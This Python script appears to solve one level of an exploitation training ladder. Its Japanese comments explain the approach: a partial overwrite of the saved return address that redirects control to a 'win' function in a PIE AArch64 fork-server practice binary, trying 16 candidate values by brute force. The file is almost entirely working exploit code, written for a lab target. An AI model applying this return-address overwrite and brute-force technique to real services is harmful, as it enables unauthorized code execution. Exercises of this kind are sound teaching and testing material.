"""PIE の下位2バイト書き換え（fork サーバで同一ベースのまま）（Lv18）。"""

from .common import *

from . import marker as stage_marker
from .registry import LEVELS


def main() -> bool:
    """PIE の下位 16 ビットだけ書き換えて総当たりする。

    PIE のベースはページ境界なので、戻り先の下位 12 ビットはバイナリ内のオフセット
    そのもの。下位 2 バイトを書けば、ページ内の狙った位置には確実に着地する。
    残る不明は 64KB ブロック内のページ番号 4 ビットだけで、候補は 16 通り。
    fork サーバなら子ごとにベースが変わらないので、16 回試せば必ず当たる。
    """
    elf = ELF(binary("hello_aarch64_piebrute"), checksec=False)
    win_off = elf.symbols["win"]

    io = spawn("hello_aarch64_piebrute", no_aslr=not LEVELS["Lv18"]["aslr"])
    try:
        for k in range(16):
            v = (win_off + (k << 12)) & 0xFFFF          # ページ番号の 4 ビットを振る
            data = b"A" * 256 + b"B" * 8 + p16(v)       # 保存 x29 を埋め、x30 の下位 2 バイトだけ書く
            io.send(bytes([len(data) & 0xFF, len(data) >> 8]) + data)
            out = b""
            while b"child exit" not in out and b"child signal" not in out:
                chunk = io.recv(timeout=2)
                if not chunk:
                    log.debug(f"lv18 k={k}: 子の応答待機中にタイムアウト／EOF（out={out!r}）")
                    break
                out += chunk
            if stage_marker(18).encode() in out:
                log.success(f"k={k} v={v:#06x} win={win_off:#x}（{k + 1} 回目で当たり）")
                print(stage_marker(18))
                return True
    finally:
        io.close()
    log.failure("下位 2 バイト 16 通りのいずれでも win へ到達しなかった")
    return False


def run() -> bool:
    return main()
